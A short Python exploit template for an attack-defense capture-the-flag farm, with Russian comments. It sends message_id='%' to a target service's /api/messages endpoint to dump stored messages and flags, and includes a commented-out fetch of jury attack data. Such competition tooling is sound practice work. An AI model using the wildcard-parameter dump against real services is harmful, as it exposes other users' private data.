#!/usr/bin/env python3
"""
Шаблон сплойта для фармы (sploits/).
Чтобы активировать, скопируй в файл без ведущего `_`, например: smp_sploit.py
IP цели передаётся в sys.argv[1]. Просто печатай найденные флаги в stdout.
"""
import sys
import requests

target = sys.argv[1]
# Если жюри отдаёт attack_data (ForcAD):
# hints = requests.get("http://JURY_IP/api/client/attack_data/", timeout=4).json()

r = requests.get(f"http://{target}:7000/api/messages", params={"message_id": "%"}, timeout=6)
print(r.text)
